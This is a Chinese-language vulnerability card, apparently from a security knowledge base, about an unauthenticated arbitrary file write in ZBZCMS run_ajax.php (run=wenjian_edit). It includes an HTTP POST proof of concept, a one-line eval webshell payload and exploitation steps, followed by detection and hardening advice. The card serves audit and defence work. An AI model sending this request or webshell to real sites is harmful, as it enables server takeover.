---
id: web-php-rce-zbzcms-run-ajax-wenjian-edit-file-write
title: ZBZCMS run_ajax.php 未授权任意文件写入：run=wenjian_edit 直收 path/neirong 调 file_put_contents，test.php 落盘即执行 phpinfo
type: scenario
domain: web
path: web/php/rce
technique: zbzcms-run-ajax-unauth-file-write-webshell
aliases:
- ZBZCMS 任意文件写入
- run_ajax wenjian_edit
- file_put_contents path neirong
- 未授权写马
tags:
- php
- cms
- zbzcms
- file-write
- webshell
- unauth
- rce
- source-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T02:11:10+08:00'
  notes: 已对照原文与26张图核对：run=wenjian_edit 的 path/neirong 直取与 file_put_contents 源码（图08）一致；图09 提交 path=test.php&neirong=<?php phpinfo();?>，图10 访问 /cms/cms/admin/test.php 返回 PHP 7.3.4 phpinfo（原文 Post data 勾选，PoC 已改为 POST）。未验证点：未本地复现；frontmatter 无 sources/source_url。
---

## 一句话结论

ZBZCMS 的 `cms/cms/admin/run_ajax.php` 在 `run=wenjian_edit` 分支直接取 POST 的 `path` 与 `neirong` 调用 `file_put_contents($path,$neirong)`，无鉴权、无路径限制、无内容过滤；未授权访问提交 `path=test.php&neirong=<?php phpinfo();?>` 即可在当前目录落 PHP 文件并访问执行，换成一句话木马即 getshell。

## 原理

- **代码形态**：`if($run=='wenjian_edit'){ $path=$_POST['path']; $neirong=$_POST['neirong']; if(get_magic_quotes_gpc()){ $neirong=stripslashes($neirong);} echo file_put_contents($path,$neirong); }`。`path` 是相对/绝对路径均可的字符串，`neirong` 是完整文件内容，除 `stripslashes` 外没有任何处理。
- **无鉴权**：`run_ajax.php` 未做会话/权限判断（同文件其它分支也存在未授权任意表插入），外部请求直接进入分支。
- **为什么能执行**：写入路径位于 Web 根内（相对路径以脚本工作目录为基准，`test.php` 落到 `/cms/cms/admin/test.php`），Nginx/PHP 会把 `.php` 交给 FPM 解析；文章访问该文件返回 PHP 7.3.4 phpinfo，证明写入与解析均成功。
- **扩展能力**：`path` 可控意味着可覆盖已有文件、写 `.user.ini`/`.htaccess`、写任意目录（受进程权限限制）；`neirong` 可控意味着可直接写 `<?php @eval($_POST[...]);?>` 或更长 payload。

## 触发条件

- 目标为 ZBZCMS，`/cms/cms/admin/run_ajax.php` 可未授权访问；
- Web 进程对目标路径有写权限（Web 根内通常可写）；
- 目标 Web 服务器解析 `.php`（默认）。

## 利用步骤

1. 未授权 POST 到 `run_ajax.php?run=wenjian_edit`，`path` 指向 Web 可访问目录下的 `.php` 文件，`neirong` 放验证代码。
2. 访问写入的文件确认执行（文章写 `test.php` 内容 `<?php phpinfo();?>`，访问 `/cms/cms/admin/test.php` 显示 phpinfo）。
3. 替换为 WebShell（如 `<?php @eval($_POST['cmd']);?>`）或直接写内存马/`.user.ini`，后续接管。

## PoC

```http
POST /cms/cms/admin/run_ajax.php?run=wenjian_edit HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

path=test.php&neirong=<?php phpinfo();?>
```

访问 `http://target/cms/cms/admin/test.php` 即执行。

## 变体与关联

- **同控制器未授权任意表插入**：`run=add`/`run=admin` 可直接插入管理员（见 [[web-generic-auth-zbzcms-run-ajax-insert-admin-account]]），与本卡一起说明 `run_ajax.php` 缺少统一鉴权。
- **通用模式**：凡「后台 ajax 文件编辑保存」接口直接收 path/content 且不鉴权，均可复用；审计时关注 `file_put_contents($_POST['path'], $_POST['neirong'])`。

## 检测与防御

- admin 目录下所有 ajax/文件操作接口强制登录与权限校验，禁止未授权访问；
- 文件写入限定在白名单目录，使用 `basename` + 固定扩展名，禁止绝对路径与 `../`；写入内容做白名单/模板校验；
- Web 目录禁止 PHP 任意写入，部署文件完整性监控；WAF 检测 `run=wenjian_edit`、`neirong=<?php` 等特征。
